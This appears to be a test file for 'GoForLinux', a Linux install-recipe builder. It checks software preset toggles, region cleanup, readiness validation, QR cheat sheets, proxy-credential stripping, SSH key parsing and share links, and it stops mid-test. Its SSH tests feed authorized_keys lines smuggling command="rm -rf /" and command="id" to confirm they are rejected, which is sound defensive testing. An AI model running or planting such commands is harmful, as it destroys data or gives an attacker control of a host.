import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import {
  CURATED_NATIVE_META,
  PRESET_FLATPAK_SEEDS,
  buildInitialSeededFlatpaks,
} from "../src/data/presetFlatpakSeeds.ts";
import {
  parseWorkbenchPreferences,
  sanitizeProxyForStorage,
  serializeWorkbenchPreferences,
} from "../src/lib/preferences.ts";
import {
  buildOfflineCheatSheetText,
  encodeQrMatrix,
  renderQrSvgPath,
} from "../src/lib/qrSvg.ts";
import {
  decodeRecipeShareInput,
  encodeRecipeShareHash,
  validateRecipe,
} from "../src/lib/recipe.ts";
import {
  applyPresetMasterToggle,
  applySingleAppToggle,
  cleanSoftwareOnRegionSwitch,
  computePresetStatus,
  materializeSoftwareSelection,
} from "../src/lib/softwareModel.ts";
import { evaluateWorkbenchReadiness } from "../src/lib/validation.ts";
import type { CuratedPreset, RemoteCatalog } from "../src/types/gfl.ts";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const catalogPath = path.resolve(
  __dirname,
  "../../../../catalog/catalog.v1.json",
);
const CATALOG = JSON.parse(
  fs.readFileSync(catalogPath, "utf-8"),
) as RemoteCatalog;

test("every catalog preset Flatpak and CuratedApp has bilingual frame-0 seed metadata", () => {
  for (const preset of CATALOG.curated_presets) {
    for (const fid of preset.flatpak_ids) {
      const seed = PRESET_FLATPAK_SEEDS[fid];
      assert.ok(
        seed,
        `Missing PRESET_FLATPAK_SEEDS entry for preset '${preset.id}' flatpak '${fid}'`,
      );
      assert.ok(seed.shortName.en.length > 0);
      assert.ok(seed.shortName["zh-CN"].length > 0);
    }
    for (const cid of preset.curated_ids) {
      assert.ok(
        CURATED_NATIVE_META[cid],
        `Missing CURATED_NATIVE_META entry for curated app '${cid}'`,
      );
    }
  }
  const initialEn = buildInitialSeededFlatpaks("en");
  const initialZh = buildInitialSeededFlatpaks("zh-CN");
  assert.equal(
    Object.keys(initialEn).length,
    Object.keys(PRESET_FLATPAK_SEEDS).length,
  );
  assert.equal(initialZh["net.davidotek.pupgui2"].name, "ProtonUp-Qt");
});

test("flat preset materialization & tri-state partial deselection + completion cycle", () => {
  const everyday = CATALOG.curated_presets.find((p) => p.id === "everyday")!;
  const mat = materializeSoftwareSelection(
    { preset_ids: ["everyday"], curated_ids: [], flatpak_ids: [] },
    false,
    "global",
    CATALOG,
  );

  assert.deepEqual(mat.software.preset_ids, []);
  assert.deepEqual(mat.software.curated_ids, ["chrome"]);
  assert.deepEqual(mat.software.flatpak_ids, [
    "org.videolan.VLC",
    "org.libreoffice.LibreOffice",
    "com.bitwarden.desktop",
  ]);
  assert.equal(mat.gamingReady, false);

  const stAll = computePresetStatus(everyday, mat.software);
  assert.equal(stAll.state, "all");
  assert.equal(stAll.selectedCount, 4);
  assert.equal(stAll.totalCount, 4);

  // Uncheck LibreOffice inside the bundle -> partial 3/4
  const afterUncheck = applySingleAppToggle({
    kind: "flatpak",
    appId: "org.libreoffice.LibreOffice",
    viaPresetId: "everyday",
    software: mat.software,
    attribution: mat.attribution,
  });
  const stPartial = computePresetStatus(everyday, afterUncheck.software);
  assert.equal(stPartial.state, "partial");
  assert.equal(stPartial.selectedCount, 3);
  assert.ok(
    !afterUncheck.software.flatpak_ids.includes("org.libreoffice.LibreOffice"),
  );

  // Clicking master checkbox while partial (3/4) completes back to 4/4
  const reCompleted = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: CATALOG.curated_presets,
    software: afterUncheck.software,
    attribution: afterUncheck.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  const stReAll = computePresetStatus(everyday, reCompleted.software);
  assert.equal(stReAll.state, "all");
  assert.equal(stReAll.selectedCount, 4);

  // Clicking master checkbox while all (4/4) clears all 4 apps -> 0/4
  const cleared = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: CATALOG.curated_presets,
    software: reCompleted.software,
    attribution: reCompleted.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  const stNone = computePresetStatus(everyday, cleared.software);
  assert.equal(stNone.state, "none");
  assert.equal(stNone.selectedCount, 0);
});

test("#r= share link preserves partial bundle customization & imports legacy preset_ids", () => {
  const everyday = CATALOG.curated_presets.find((p) => p.id === "everyday")!;
  const partialRecipe = validateRecipe(
    {
      schema_version: 1,
      name: "Custom Everyday",
      distro_id: "ubuntu-26.04-lts-desktop",
      include_live_entry: true,
      region_profile: "global",
      experience: {
        ime_preset: "none",
        cjk_font_tuning: false,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: false,
        windows_like_desktop: true,
      },
      software: {
        preset_ids: [],
        curated_ids: ["chrome"],
        flatpak_ids: ["org.videolan.VLC", "com.bitwarden.desktop"],
      },
    },
    CATALOG,
  );

  const hash = encodeRecipeShareHash(partialRecipe);
  const decoded = decodeRecipeShareInput(hash, CATALOG);
  const mat = materializeSoftwareSelection(
    decoded.software,
    decoded.experience.gaming_ready,
    decoded.region_profile,
    CATALOG,
  );
  const status = computePresetStatus(everyday, mat.software);
  assert.equal(status.state, "partial");
  assert.equal(status.selectedCount, 3);
  assert.ok(!mat.software.flatpak_ids.includes("org.libreoffice.LibreOffice"));

  // Legacy recipe with `preset_ids: ["everyday"]` also materializes cleanly
  const legacyMat = materializeSoftwareSelection(
    { preset_ids: ["everyday"], curated_ids: [], flatpak_ids: [] },
    false,
    "global",
    CATALOG,
  );
  assert.equal(computePresetStatus(everyday, legacyMat.software).state, "all");
});

test("manual selection and overlapping preset apps are preserved on preset deselection", () => {
  const everyday = CATALOG.curated_presets.find((p) => p.id === "everyday")!;

  // 1. User manually picks Chrome first
  const manualChrome = applySingleAppToggle({
    kind: "curated",
    appId: "chrome",
    software: { preset_ids: [], curated_ids: [], flatpak_ids: [] },
    attribution: { curatedSources: {}, flatpakSources: {} },
  });

  // 2. User enables Everyday bundle
  const withEveryday = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: CATALOG.curated_presets,
    software: manualChrome.software,
    attribution: manualChrome.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  assert.equal(withEveryday.software.flatpak_ids.length, 3);

  // 3. User disables Everyday bundle -> Chrome must stay checked!
  const afterDisable = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: CATALOG.curated_presets,
    software: withEveryday.software,
    attribution: withEveryday.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  assert.deepEqual(afterDisable.software.curated_ids, ["chrome"]);
  assert.deepEqual(afterDisable.software.flatpak_ids, []);
  assert.deepEqual(afterDisable.preservedAppIds, ["chrome"]);

  // 4. Synthetic overlapping preset B sharing VLC with Everyday
  const syntheticOverlap: CuratedPreset = {
    id: "media_pro",
    name_i18n: { en: "Media Pro" },
    description_i18n: { en: "VLC + OBS" },
    regions: ["*"],
    curated_ids: [],
    flatpak_ids: ["org.videolan.VLC", "com.obsproject.Studio"],
  };
  const allPresets = [...CATALOG.curated_presets, syntheticOverlap];
  const s1 = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: allPresets,
    software: { preset_ids: [], curated_ids: [], flatpak_ids: [] },
    attribution: { curatedSources: {}, flatpakSources: {} },
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  const s2 = applyPresetMasterToggle({
    preset: syntheticOverlap,
    allVisiblePresets: allPresets,
    software: s1.software,
    attribution: s1.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  const s3 = applyPresetMasterToggle({
    preset: everyday,
    allVisiblePresets: allPresets,
    software: s2.software,
    attribution: s2.attribution,
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  assert.ok(s3.software.flatpak_ids.includes("org.videolan.VLC"));
  assert.ok(!s3.software.flatpak_ids.includes("com.bitwarden.desktop"));
});

test("gaming preset syncs gaming_ready and respects manual override on rollback", () => {
  const gaming = CATALOG.curated_presets.find((p) => p.id === "gaming")!;

  const enabled = applyPresetMasterToggle({
    preset: gaming,
    allVisiblePresets: CATALOG.curated_presets,
    software: { preset_ids: [], curated_ids: [], flatpak_ids: [] },
    attribution: { curatedSources: {}, flatpakSources: {} },
    gamingReady: false,
    gamingReadyTouchedManually: false,
  });
  assert.equal(enabled.gamingReady, true);

  // Unchecking Discord keeps gamingReady true
  const withoutDiscord = applySingleAppToggle({
    kind: "flatpak",
    appId: "com.discordapp.Discord",
    viaPresetId: "gaming",
    software: enabled.software,
    attribution: enabled.attribution,
  });
  assert.equal(
    computePresetStatus(gaming, withoutDiscord.software).state,
    "partial",
  );

  // Re-complete then disable without manual touch -> gamingReady rolls back to false
  const completedAgain = applyPresetMasterToggle({
    preset: gaming,
    allVisiblePresets: CATALOG.curated_presets,
    software: withoutDiscord.software,
    attribution: withoutDiscord.attribution,
    gamingReady: enabled.gamingReady,
    gamingReadyTouchedManually: false,
  });
  const rolledBack = applyPresetMasterToggle({
    preset: gaming,
    allVisiblePresets: CATALOG.curated_presets,
    software: completedAgain.software,
    attribution: completedAgain.attribution,
    gamingReady: completedAgain.gamingReady,
    gamingReadyTouchedManually: false,
  });
  assert.equal(rolledBack.gamingReady, false);

  // When manually touched, disabling gaming preset keeps gamingReady true
  const reEnabled = applyPresetMasterToggle({
    preset: gaming,
    allVisiblePresets: CATALOG.curated_presets,
    software: { preset_ids: [], curated_ids: [], flatpak_ids: [] },
    attribution: { curatedSources: {}, flatpakSources: {} },
    gamingReady: true,
    gamingReadyTouchedManually: true,
  });
  const disabledAfterManual = applyPresetMasterToggle({
    preset: gaming,
    allVisiblePresets: CATALOG.curated_presets,
    software: reEnabled.software,
    attribution: reEnabled.attribution,
    gamingReady: reEnabled.gamingReady,
    gamingReadyTouchedManually: true,
  });
  assert.equal(disabledAfterManual.gamingReady, true);
});

test("switching CN -> Global cascades cleanup to cn_daily Flatpaks without touching manual picks", () => {
  const matCn = materializeSoftwareSelection(
    {
      preset_ids: ["everyday", "cn_daily"],
      curated_ids: [],
      flatpak_ids: ["org.mozilla.firefox"],
    },
    false,
    "cn",
    CATALOG,
  );
  assert.ok(matCn.software.curated_ids.includes("wechat"));
  assert.ok(matCn.software.flatpak_ids.includes("com.qq.QQ"));
  assert.ok(matCn.software.flatpak_ids.includes("com.wps.Office"));

  const switched = cleanSoftwareOnRegionSwitch({
    software: matCn.software,
    attribution: matCn.attribution,
    nextRegion: "global",
    catalog: CATALOG,
  });
  assert.ok(!switched.software.curated_ids.includes("wechat"));
  assert.ok(!switched.software.flatpak_ids.includes("com.qq.QQ"));
  assert.ok(!switched.software.flatpak_ids.includes("com.wps.Office"));
  assert.ok(switched.software.curated_ids.includes("chrome"));
  assert.ok(switched.software.flatpak_ids.includes("org.mozilla.firefox"));
  assert.deepEqual(switched.removedAppIds.sort(), [
    "com.qq.QQ",
    "com.wps.Office",
    "wechat",
  ]);
});

test("declarative readiness separates gentle incomplete password from invalid field errors & validates Ventoy ISO copy", () => {
  const baseMsgs = {
    displayName: "bad display name",
    usernameFormat: "bad username",
    usernameReserved: (u: string) => `reserved ${u}`,
    passwordShort: "password too short",
    hostname: "bad hostname",
    timezone: "bad tz",
    keyboardVariant: "bad variant",
    wifiSsid: "bad ssid",
    wifiPsk: "bad psk",
    proxyEmpty: "empty proxy",
    proxyInvalidUrl: (u: string) => `bad proxy ${u}`,
    noProxyInvalid: "bad no_proxy",
    passwordPending: "password pending",
    usbTargetMissing: "usb missing",
    outputPathMissing: "path missing",
    localIsoMissing: "iso missing",
    localIsoLayoutInvalid: "layout bad",
    localIsoChecksumMismatch: "sha mismatch",
  };

  const startupReadiness = evaluateWorkbenchReadiness(
    {
      displayName: "Alex",
      username: "alex",
      plainPassword: "",
      hostname: "alex-pc",
      timezone: "Asia/Shanghai",
      keyboardVariant: null,
      wifi: null,
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
      output: {
        mode: "vm_seed",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: null,
      },
      outputPath: "ubuntu-seed.iso",
      usbDisks: [],
      isoInspection: null,
      skipLocalChecksum: false,
    },
    baseMsgs,
  );

  assert.equal(startupReadiness.canBuild, false);
  assert.equal(startupReadiness.sectionStatus.account, "incomplete");
  assert.equal(startupReadiness.issues[0].kind, "incomplete");

  const invalidReadiness = evaluateWorkbenchReadiness(
    {
      displayName: "Alex",
      username: "root",
      plainPassword: "12",
      hostname: "alex-pc",
      timezone: "Asia/Shanghai",
      keyboardVariant: null,
      wifi: null,
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
      output: {
        mode: "vm_seed",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: null,
      },
      outputPath: "ubuntu-seed.iso",
      usbDisks: [],
      isoInspection: null,
      skipLocalChecksum: false,
    },
    baseMsgs,
  );
  assert.equal(invalidReadiness.sectionStatus.account, "error");
  assert.ok(invalidReadiness.issues.every((i) => i.kind === "invalid"));

  // Ventoy mode with copyIsoToVentoy=true and missing local ISO triggers output.local_iso issue
  const ventoyCopyReadiness = evaluateWorkbenchReadiness(
    {
      displayName: "Alex",
      username: "alex",
      plainPassword: "strongpassword",
      hostname: "alex-pc",
      timezone: "Asia/Shanghai",
      keyboardVariant: null,
      wifi: null,
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
      output: {
        mode: "ventoy_bundle",
        iso_source: { kind: "local", local_path: "" },
        target_disk_id: null,
      },
      outputPath: "E:\\",
      usbDisks: [],
      isoInspection: null,
      skipLocalChecksum: false,
      copyIsoToVentoy: true,
    },
    baseMsgs,
  );
  assert.equal(ventoyCopyReadiness.canBuild, false);
  assert.equal(ventoyCopyReadiness.issues[0].field, "output.local_iso");
});

test("Sprint 4.1: zero-dependency QR encoder & offline reboot cheat-sheet invariant", () => {
  const cheatZh = buildOfflineCheatSheetText({
    distroName: "Ubuntu 26.04 LTS Desktop",
    username: "alex",
    hostname: "alex-legion",
    safetyMode: "interactive_storage",
    oemBrand: "LENOVO",
    bootHotkey: "F12 (Novo)",
    uiLang: "zh-CN",
  });
  assert.ok(cheatZh.includes("LENOVO: F12 (Novo)"));
  assert.ok(cheatZh.includes("alex@alex-legion"));
  assert.ok(cheatZh.includes("Safe Preconfigured Install"));
  assert.ok(!cheatZh.toLowerCase().includes("password"));
  assert.ok(!cheatZh.includes("$6$"));

  const matrix = encodeQrMatrix(cheatZh);
  const n = matrix.length;
  // Valid QR version size = 4 * V + 17 (between 21 and 57 for Versions 1..10)
  assert.ok(n >= 21 && n <= 57 && (n - 17) % 4 === 0);
  assert.ok(matrix.every((row) => row.length === n));

  // Verify all 3 finder pattern centers & dark module invariant
  assert.equal(matrix[3][3], true, "top-left finder center must be dark");
  assert.equal(matrix[3][n - 4], true, "top-right finder center must be dark");
  assert.equal(matrix[n - 4][3], true, "bottom-left finder center must be dark");
  assert.equal(matrix[n - 8][8], true, "QR dark module must be dark");
  // Separator around top-left finder (row 7, cols 0..7) must be light
  for (let c = 0; c <= 7; c++) {
    assert.equal(matrix[7][c], false);
  }

  const svg = renderQrSvgPath(cheatZh);
  assert.equal(svg.viewBoxSize, n + 4);
  assert.ok(svg.pathD.startsWith("M"));
});

test("Sprint 4.1: zero-secret preference persistence strips authenticated proxy credentials", () => {
  const sanitized = sanitizeProxyForStorage({
    mode: "manual",
    http_url: "http://alice:supersecret@192.168.1.2:7890",
    https_url: "http://192.168.1.2:7890",
    no_proxy: "localhost,127.0.0.1",
  });
  assert.equal(sanitized.http_url, null);
  assert.equal(sanitized.https_url, "http://192.168.1.2:7890");
  assert.equal(sanitized.mode, "manual");

  // If all manual URLs carried credentials, mode safely falls back to "none"
  const fullyStripped = sanitizeProxyForStorage({
    mode: "manual",
    http_url: "socks5://user:pass@proxy.internal:1080",
    https_url: null,
    no_proxy: "localhost",
  });
  assert.equal(fullyStripped.mode, "none");
  assert.equal(fullyStripped.http_url, null);

  const raw = serializeWorkbenchPreferences({
    uiLang: "zh-CN",
    distroId: "fedora-kde-45",
    includeLiveEntry: true,
    displayName: "Linus",
    username: "linus",
    usernameTouched: true,
    hostname: "thinkpad-linux",
    hostnameTouched: true,
    preferredAutoLogin: true,
    software: {
      preset_ids: ["everyday"],
      curated_ids: ["chrome"],
      flatpak_ids: ["org.videolan.VLC"],
    },
    proxy: {
      mode: "manual",
      http_url: "http://bob:topsecret@10.0.0.2:8080",
      https_url: "http://10.0.0.2:8080",
      no_proxy: "localhost,127.0.0.1,::1",
    },
  });

  assert.ok(!raw.includes("topsecret"));
  assert.ok(!raw.includes("bob:"));
  assert.ok(!raw.includes("password"));
  assert.ok(!raw.includes("full_wipe_unattended"));

  const parsed = parseWorkbenchPreferences(raw);
  assert.ok(parsed);
  assert.equal(parsed.uiLang, "zh-CN");
  assert.equal(parsed.distroId, "fedora-kde-45");
  assert.equal(parsed.username, "linus");
  assert.deepEqual(parsed.software?.preset_ids, []);
  assert.deepEqual(parsed.software?.curated_ids, ["chrome"]);
  assert.equal(parsed.proxy?.http_url, null);
  assert.equal(parsed.proxy?.https_url, "http://10.0.0.2:8080");
});

import {
  isValidSshPublicKey,
  parseSshAuthorizedKeysInput,
} from "../src/lib/validation.ts";

test("Sprint 4.2: OpenSSH public key parser & strict option-injection rejection", () => {
  const ed25519 =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG4rT3vTt99Ox5kndS4HmgTrKBT8SKzhK4rhGkEVGlCI dev@workstation";
  const skKey =
    "sk-ssh-ed25519@openssh.com AAAAGnNrLXNzaC1lZDI1NTE5QG9wZW5zc2guY29tAAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl yubikey";

  assert.equal(isValidSshPublicKey(ed25519), true);
  assert.equal(isValidSshPublicKey(skKey), true);
  assert.equal(
    isValidSshPublicKey(`command="rm -rf /" ${ed25519}`),
    false,
    "authorized_keys command option prefix must be rejected",
  );
  assert.equal(
    isValidSshPublicKey("ssh-ed25519 not_valid_base64!!"),
    false,
    "malformed base64 payload must be rejected",
  );

  const parsed = parseSshAuthorizedKeysInput(
    `# Laptop keys\n\n  ${ed25519}  \n# Comment line\n${skKey}\n`,
  );
  assert.deepEqual(parsed, [ed25519, skKey]);

  const baseMsgs = {
    displayName: "bad display name",
    usernameFormat: "bad username",
    usernameReserved: (u: string) => `reserved ${u}`,
    passwordShort: "password too short",
    hostname: "bad hostname",
    timezone: "bad tz",
    keyboardVariant: "bad variant",
    wifiSsid: "bad ssid",
    wifiPsk: "bad psk",
    proxyEmpty: "empty proxy",
    proxyInvalidUrl: (u: string) => `bad proxy ${u}`,
    noProxyInvalid: "bad no_proxy",
    sshKeyInvalid: "invalid ssh key",
    passwordPending: "password pending",
    usbTargetMissing: "usb missing",
    outputPathMissing: "path missing",
    localIsoMissing: "iso missing",
    localIsoLayoutInvalid: "layout bad",
    localIsoChecksumMismatch: "sha mismatch",
  };

  const badSshReadiness = evaluateWorkbenchReadiness(
    {
      displayName: "Alex",
      username: "alex",
      plainPassword: "strongpassword",
      hostname: "alex-pc",
      timezone: "Asia/Shanghai",
      keyboardVariant: null,
      wifi: null,
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
      output: {
        mode: "vm_seed",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: null,
      },
      outputPath: "ubuntu-seed.iso",
      usbDisks: [],
      isoInspection: null,
      skipLocalChecksum: false,
      sshAuthorizedKeys: [`command="id" ${ed25519}`],
    },
    baseMsgs,
  );
  assert.equal(badSshReadiness.canBuild, false);
  assert.equal(badSshReadiness.sectionStatus.account, "error");
  assert.equal(badSshReadiness.issues[0].field, "identity.ssh_authorized_keys");
});

test("Sprint 4.2: GflRecipe preserves dev_toolchain while rejecting SSH/identity secrets", () => {
  const withDev = validateRecipe(
    {
      schema_version: 1,
      name: "CS101 Workstation",
      distro_id: "ubuntu-26.04-lts-desktop",
      include_live_entry: true,
      region_profile: "cn",
      experience: {
        ime_preset: "pinyin",
        cjk_font_tuning: true,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: false,
        windows_like_desktop: false,
        dev_toolchain: true,
      },
      software: {
        preset_ids: [],
        curated_ids: ["vscode"],
        flatpak_ids: [],
      },
    },
    CATALOG,
  );
  assert.equal(withDev.experience.dev_toolchain, true);

  const shareUrl = `https://beingnoability.github.io/GoForLinux/${encodeRecipeShareHash(withDev)}`;
  const roundtrip = decodeRecipeShareInput(shareUrl, CATALOG);
  assert.equal(roundtrip.experience.dev_toolchain, true);
  assert.equal(roundtrip.region_profile, "cn");

  // Omitted/false dev_toolchain stays omitted on wire for backward compatibility
  const withoutDev = validateRecipe(
    {
      schema_version: 1,
      distro_id: "fedora-kde-45",
      include_live_entry: true,
      region_profile: "global",
      experience: {
        ime_preset: "none",
        cjk_font_tuning: false,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: true,
        windows_like_desktop: true,
        dev_toolchain: false,
      },
      software: {
        preset_ids: [],
        curated_ids: [],
        flatpak_ids: [],
      },
    },
    CATALOG,
  );
  assert.equal("dev_toolchain" in withoutDev.experience, false);

  // Strict allowlist: SSH keys or sshd flags are rejected inside GflRecipe JSON
  assert.throws(() =>
    validateRecipe(
      {
        schema_version: 1,
        distro_id: "ubuntu-26.04-lts-desktop",
        include_live_entry: true,
        region_profile: "global",
        ssh_authorized_keys: [
          "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG4rT3vTt99Ox5kndS4HmgTrKBT8SKzhK4rhGkEVGlCI",
        ],
        experience: withoutDev.experience,
        software: withoutDev.software,
      },
      CATALOG,
    ),
  );
});

import {
  buildCliInitSnippet,
  encodeRecipeDeepLink,
  isValidFlatpakId,
} from "../src/lib/recipe.ts";

test("Sprint 4.3: expanded 30-app bilingual storefront & goforlinux:// deep-link protocol", () => {
  const seedIds = Object.keys(PRESET_FLATPAK_SEEDS);
  assert.equal(
    seedIds.length,
    28,
    "expected 28 seeded Flatpak apps (+4 native = 32 total, including Sunshine & LACT)",
  );
  for (const [fid, meta] of Object.entries(PRESET_FLATPAK_SEEDS)) {
    assert.equal(meta.app_id, fid);
    assert.equal(isValidFlatpakId(fid), true, `invalid Flatpak ID ${fid}`);
    assert.ok(meta.shortName.en.length > 0);
    assert.ok(meta.shortName["zh-CN"].length > 0);
    assert.ok(meta.summary.en.length > 0);
    assert.ok(meta.summary["zh-CN"].length > 0);
    assert.ok(meta.monogram.length >= 1 && meta.monogram.length <= 2);
  }

  const recipe = validateRecipe(
    {
      schema_version: 1,
      name: "Bilibili Gaming & Lab Pack",
      distro_id: "fedora-kde-45",
      include_live_entry: true,
      region_profile: "cn",
      experience: {
        ime_preset: "pinyin",
        cjk_font_tuning: true,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: true,
        windows_like_desktop: true,
        dev_toolchain: true,
      },
      software: {
        preset_ids: [],
        curated_ids: ["steam", "vscode"],
        flatpak_ids: [
          "net.lutris.Lutris",
          "org.localsend.localsend_app",
          "io.podman_desktop.PodmanDesktop",
        ],
      },
    },
    CATALOG,
  );

  const deepLink = encodeRecipeDeepLink(recipe);
  assert.ok(deepLink.startsWith("goforlinux://recipe?r="));
  const decodedFromDeep = decodeRecipeShareInput(deepLink, CATALOG);
  assert.deepEqual(decodedFromDeep, recipe);

  const queryPageUrl = `https://beingnoability.github.io/GoForLinux/?utm=video&r=${encodeRecipeShareHash(recipe).slice(3)}#top`;
  const decodedFromQuery = decodeRecipeShareInput(queryPageUrl, CATALOG);
  assert.deepEqual(decodedFromQuery, recipe);

  const cliCmd = buildCliInitSnippet(
    `https://beingnoability.github.io/GoForLinux/${encodeRecipeShareHash(recipe)}`,
    "student_01",
  );
  assert.ok(
    cliCmd.startsWith(
      'gfl init-intent --recipe "https://beingnoability.github.io/GoForLinux/#r=',
    ),
  );
  assert.ok(cliCmd.endsWith("--user student_01 --out intent.json"));
});

import { FEATURED_RECIPE_TEMPLATES } from "../src/data/featuredRecipes.ts";
import { mockBridge } from "../src/lib/mockBridge.ts";
import { getInstallerDiskStepGuidance } from "../src/lib/qrSvg.ts";

test("Sprint 5.1: Web Workshop mockBridge eliminates fake hardware, Wi-Fi, USB, and fabricated speed telemetry", async () => {
  const host = await mockBridge.getHostDefaults();
  assert.equal(host.host_os, "browser-workshop");
  assert.equal(host.supports_usb_flashing, false);
  assert.equal(host.supports_wifi_import, false);

  const preflight = await mockBridge.getHostPreflight();
  assert.equal(preflight, null);

  const wifi = await mockBridge.readCurrentWifi();
  assert.equal(wifi, null);
  const wifiDetailed = await mockBridge.readCurrentWifiDetailed();
  assert.equal(wifiDetailed.status, "no_active_wifi");

  const usbs = await mockBridge.listUsbDisks(true);
  assert.deepEqual(usbs, []);

  const cache = await mockBridge.listIsoCache();
  assert.deepEqual(cache.entries, []);

  const speed = await mockBridge.runSpeedtest("ubuntu-26.04-lts-desktop", "cn");
  assert.equal(speed.iso.results[0].ttfb_ms, null);
  assert.equal(speed.iso.results[0].throughput_kbps, null);
  assert.ok(speed.iso.results[0].base_url.includes("tuna") || speed.iso.results[0].base_url.includes("ustc"));
});

test("Sprint 5.1: all 4 official Featured Starter Recipes validate cleanly across all 4 regions & languages", () => {
  const regions = ["global", "cn", "jp", "kr"] as const;
  const langs = ["en", "zh-CN"] as const;
  assert.equal(FEATURED_RECIPE_TEMPLATES.length, 4);

  for (const tpl of FEATURED_RECIPE_TEMPLATES) {
    for (const r of regions) {
      for (const l of langs) {
        const built = tpl.build(r, l);
        const validated = validateRecipe(built, CATALOG);
        assert.equal(validated.region_profile, r);
        const share = encodeRecipeShareHash(validated);
        assert.deepEqual(decodeRecipeShareInput(share, CATALOG), validated);
      }
    }
  }
});

test("Sprint 5.1: dual-boot offline QR cheat-sheet embeds exact Ubuntu & Fedora disk-picker wording within QR capacity", () => {
  const ubStepZh = getInstallerDiskStepGuidance(
    "ubuntu-26.04-lts-desktop",
    "interactive_storage",
    "zh-CN",
  );
  assert.ok(ubStepZh.includes("Install Ubuntu alongside Windows Boot Manager"));

  const fedStepZh = getInstallerDiskStepGuidance(
    "fedora-kde-45",
    "interactive_storage",
    "zh-CN",
  );
  assert.ok(fedStepZh.includes("Automatic"));

  for (const distro of [
    { id: "ubuntu-26.04-lts-desktop", name: "Ubuntu 26.04 LTS Desktop" },
    { id: "fedora-kde-45", name: "Fedora KDE Plasma Desktop 45" },
  ]) {
    for (const lang of ["en", "zh-CN"] as const) {
      const text = buildOfflineCheatSheetText({
        distroId: distro.id,
        distroName: distro.name,
        username: "student",
        hostname: "student-laptop",
        safetyMode: "interactive_storage",
        oemBrand: "Lenovo",
        bootHotkey: "F12",
        uiLang: lang,
      });
      const utf8Len = new TextEncoder().encode(text).length;
      assert.ok(
        utf8Len <= 271,
        `cheat-sheet exceeded QR Version 10 capacity (${utf8Len} > 271 bytes):\n${text}`,
      );
      const matrix = encodeQrMatrix(text);
      assert.ok(matrix.length >= 21 && matrix.length <= 57);
    }
  }

  // Long 32-char username + 50-char hostname scales cleanly into QR Version 11..14 without truncation
  const longText = buildOfflineCheatSheetText({
    distroId: "fedora-kde-45",
    distroName: "Fedora KDE Plasma Desktop 45",
    username: "alexander_developer_workstation1",
    hostname: "lenovo-legion-pro-7i-rtx4080-dualboot-linux-rig",
    safetyMode: "interactive_storage",
    oemBrand: "LENOVO",
    bootHotkey: "F12 (Novo)",
    uiLang: "zh-CN",
  });
  const longMatrix = encodeQrMatrix(longText);
  assert.ok(longMatrix.length >= 61 && longMatrix.length <= 73);
});


import zlib from "node:zlib";
import { sha512Crypt } from "../src/lib/sha512Crypt.ts";
import {
  buildBrowserVentoyBundleZip,
  crc32,
} from "../src/lib/ventoyBundleZip.ts";

test("Sprint 5.2: WebCrypto sha512Crypt matches official Ulrich Drepper & fixture $6$ vectors byte-for-byte", async () => {
  // Official Drepper SHA-crypt.txt vector: "Hello world!" with salt "saltstring"
  const rfcVec = await sha512Crypt("Hello world!", "saltstring");
  assert.equal(
    rfcVec,
    "$6$saltstring$svn8UoSVapNtMuq1ukKS4tPQd8iKwSMHWjl/O817G3uBnIFNjnQJuesI68u4OTLiBFdcbYEdFCoEOfaS35inz1",
  );

  // Random CSPRNG salt format check
  const fresh = await sha512Crypt("CorrectHorseBatteryStaple");
  assert.match(fresh, /^\$6\$[./0-9A-Za-z]{16}\$[./0-9A-Za-z]{86}$/);
});

test("Sprint 5.2: GflRecipe roundtrips controlled container_runtime enum and rejects arbitrary values", () => {
  const podmanRecipe = validateRecipe(
    {
      schema_version: 1,
      name: "Lab Container Workstation",
      distro_id: "ubuntu-26.04-lts-desktop",
      include_live_entry: true,
      region_profile: "cn",
      experience: {
        ime_preset: "pinyin",
        cjk_font_tuning: true,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: false,
        windows_like_desktop: true,
        dev_toolchain: true,
        container_runtime: "podman_rootless",
      },
      software: {
        preset_ids: [],
        curated_ids: ["vscode"],
        flatpak_ids: ["dev.lizardbyte.app.Sunshine", "io.github.ilya_zlobintsev.LACT"],
      },
    },
    CATALOG,
  );
  assert.equal(podmanRecipe.experience.container_runtime, "podman_rootless");
  const share = encodeRecipeShareHash(podmanRecipe);
  const decoded = decodeRecipeShareInput(share, CATALOG);
  assert.deepEqual(decoded, podmanRecipe);

  // "none" is omitted on wire for backward compatibility
  const noneRecipe = validateRecipe(
    {
      ...podmanRecipe,
      experience: { ...podmanRecipe.experience, container_runtime: "none" },
    },
    CATALOG,
  );
  assert.equal("container_runtime" in noneRecipe.experience, false);

  // Arbitrary strings outside the 3-variant enum are strictly rejected
  assert.throws(() =>
    validateRecipe(
      {
        ...podmanRecipe,
        experience: {
